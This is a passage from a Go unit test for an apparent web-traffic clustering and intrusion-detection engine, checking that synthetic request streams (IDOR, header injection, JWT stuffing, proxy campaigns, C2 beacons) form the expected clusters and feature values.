			bCl.Std[DimSVecFocusQuoteImbalance], bCl.UniqueFocusVals, bCl.Peak[DimSVecCueSQLi])
	}

	// Stream C assertions.
	var lastPrimary int64
	for i := range records {
		r := &records[i]
		if r.spec.stream != "C" {
			continue
		}
		if r.res.Alert {
			t.Fatalf("stream C benign IDOR request alerted: %+v", r.spec)
		}
		if r.obs.Envelope.Flags()&StateFlagHasPrimaryIntID == 0 {
			t.Fatal("stream C missing primary int id flag")
		}
		line := r.spec.raw
		if j := strings.IndexByte(line, '\r'); j >= 0 {
			line = line[:j]
		}
		parts := strings.Fields(line)
		path := parts[1]
		idx := strings.LastIndexByte(path, '/')
		want, err := strconv.ParseInt(path[idx+1:], 10, 64)
		if err != nil {
			t.Fatal(err)
		}
		if r.obs.Envelope.PrimaryIntID != want {
			t.Fatalf("stream C PrimaryIntID=%d want %d path=%s", r.obs.Envelope.PrimaryIntID, want, path)
		}
		lastPrimary = r.obs.Envelope.PrimaryIntID
	}
	_ = lastPrimary
	cCl := need("stream-C-nested-idor", ClusterViewActor, cKey)
	if cCl.Count != 48 || cCl.AuthFailCount != 32 || cCl.IntIDMonotonicRatio < .95 || cCl.UniqueTargets < 40 || cCl.UniqueFocusVals < 40 ||
		cCl.Centroid[DimSVecFocusScalarPurity] < .90 ||
		math.Abs(float64(cCl.Centroid[DimSVecFocusLocRole]-0.20)) > .02 {
		t.Fatalf("stream C failed: count=%d authFail=%d mono=%.3f targets=%d focusVals=%d purity=%.3f role=%.3f",
			cCl.Count, cCl.AuthFailCount, cCl.IntIDMonotonicRatio, cCl.UniqueTargets, cCl.UniqueFocusVals,
			cCl.Centroid[DimSVecFocusScalarPurity], cCl.Centroid[DimSVecFocusLocRole])
	}

	// Stream D assertions.
	dCl := need("stream-D-header-attacks", ClusterViewActor, dKey)
	if math.Abs(float64(dCl.Centroid[DimSVecFocusLocRole]-0.80)) > .02 ||
		dCl.Peak[DimSVecCueSSTIJNDI] <= .50 || dCl.Peak[DimSVecCueSQLi] <= .50 || dCl.MayResolveBenign {
		t.Fatalf("stream D failed: role=%.3f peakSSTI=%.3f peakSQLi=%.3f benign=%v",
			dCl.Centroid[DimSVecFocusLocRole], dCl.Peak[DimSVecCueSSTIJNDI], dCl.Peak[DimSVecCueSQLi], dCl.MayResolveBenign)
	}

	// Stream E assertions.
	var eBest *StateClusterSummary
	for _, s := range snaps {
		if s.View != ClusterViewCampaign {
			continue
		}
		if eCampKeys[s.Key] == 0 {
			continue
		}
		if eBest == nil || s.Count > eBest.Count {
			cp := s
			eBest = &cp
		}
	}
	// Log all campaign clusters for diagnostics.
	for _, s := range snaps {
		if s.View == ClusterViewCampaign {
			logTrafficCluster(t, "campaign", s)
		}
	}
	if eBest == nil || eBest.Count != 36 || eBest.UniqueActors < 30 ||
		eBest.Centroid[DimSVecFocusBracketDepth] <= .20 || eBest.Features[DimClusterDispClientSketch] >= .18 {
		t.Fatalf("stream E campaign failed: best=%v", eBest)
	}
	logTrafficCluster(t, "stream-E-proxy-campaign", *eBest)

	// Stream F assertions.
	fCl := need("stream-F-jwt-stuffing", ClusterViewActor, fKey)
	if fCl.Count != 36 || fCl.AuthFailCount != 36 || fCl.MaxSessionsOnIP < 30 ||
		fCl.Features[DimClusterSharedIPSessionLog] <= .65 || fCl.Features[DimClusterIATRegularity] < .90 || fCl.MayResolveBenign || fCl.UniqueActors > 2 {
		t.Fatalf("stream F failed: count=%d authFail=%d maxSess=%d feat87=%.3f feat94=%.3f benign=%v actors=%d",
			fCl.Count, fCl.AuthFailCount, fCl.MaxSessionsOnIP, fCl.Features[DimClusterSharedIPSessionLog], fCl.Features[DimClusterIATRegularity],
			fCl.MayResolveBenign, fCl.UniqueActors)
	}
	if _, ok := trafficFindSummary(sc.Snapshot(2), ClusterViewActor, fKey); !ok {
		t.Fatal("stream F actor cluster did not survive Snapshot(minCount=2)")
	}

	// Stream G assertions.
	parent, ok := sc.ParentRouteSummary(gParentKey)
	if !ok {
		t.Fatal("stream G parent route summary missing")
	}
	logTrafficCluster(t, "stream-G-parent-route", parent)
	if parent.Count != 122 {
		t.Fatalf("stream G parent route count = %d, want 122", parent.Count)
	}
	var gDominant, gRare *StateClusterSummary
	for i := range snaps {
		s := &snaps[i]
		if s.View != ClusterViewRouteShape || s.ParentRouteKey != gParentKey {
			continue
		}
		logTrafficCluster(t, fmt.Sprintf("stream-G-child-count-%d", s.Count), *s)
		if s.Count >= 100 {
			gDominant = s
		} else if s.Count == 2 {
			gRare = s
		}
	}
	if gDominant == nil || gRare == nil {
		t.Fatalf("stream G child clusters missing: dominant=%v rare=%v", gDominant, gRare)
	}
	if gDominant.Centroid[DimSVecEvasionEncoding] >= .15 {
		t.Fatalf("stream G benign CMS evasion centroid = %.3f, want <0.15", gDominant.Centroid[DimSVecEvasionEncoding])
	}
	if gBenignCamp != 0 {
		t.Fatalf("stream G benign CMS articles entered Campaign view %d times", gBenignCamp)
	}
	if skipped := sc.Stats().CampaignSkipped; skipped < 250 {
		t.Fatalf("stream G/A campaign skipped = %d, want >=250", skipped)
	} else {
		t.Logf("[stream-G/A] benign campaign hits=%d CampaignSkipped=%d", gBenignCamp, skipped)
	}
	if gDominant.Features[DimClusterParentReqShare] <= .85 || gDominant.UniqueActors < 8 {
		t.Fatalf("stream G dominant failed: share=%.3f actors=%d", gDominant.Features[DimClusterParentReqShare], gDominant.UniqueActors)
	}
	for k := DimClusterParentDevS1; k <= DimClusterParentDevS4; k++ {
		if gDominant.Features[k] >= .10 {
			t.Fatalf("stream G dominant deviation[%d]=%.3f want <0.10", k, gDominant.Features[k])
		}
	}
	if gRare.Features[DimClusterParentReqShare] >= .05 || gRare.MayResolveBenign {
		t.Fatalf("stream G rare outlier failed: share=%.3f benign=%v", gRare.Features[DimClusterParentReqShare], gRare.MayResolveBenign)
	}
	rareDev := float32(0)
	for k := DimClusterParentDevS1; k <= DimClusterParentDevS4; k++ {
		if gRare.Features[k] > rareDev {
			rareDev = gRare.Features[k]
		}
	}
	if rareDev <= .12 {
		t.Fatalf("stream G rare parent subspace deviation=%.3f want >0.12", rareDev)
	}

	// Stream H AI cadence assertion.
	hAI := need("stream-H-ai-cadence", ClusterViewActor, hAIKey)
	if hAI.UniqueRoutes < 8 || hAI.Features[DimClusterTimingBeaconAICadence] < .75 {
		t.Fatalf("stream H AI failed: routes=%d feat95=%.3f", hAI.UniqueRoutes, hAI.Features[DimClusterTimingBeaconAICadence])
	}
	// Stream H C2 beacon assertion.
	hC2 := need("stream-H-c2-beacon", ClusterViewActor, hC2Key)
	if hC2.UniqueRoutes != 1 || hC2.Features[DimClusterTimingBeaconAICadence] < .65 || hC2.Centroid[DimSVecTLSStackCoherence] > .20 {
		t.Fatalf("stream H C2 failed: routes=%d feat95=%.3f tls=%.3f",
			hC2.UniqueRoutes, hC2.Features[DimClusterTimingBeaconAICadence], hC2.Centroid[DimSVecTLSStackCoherence])
	}
}
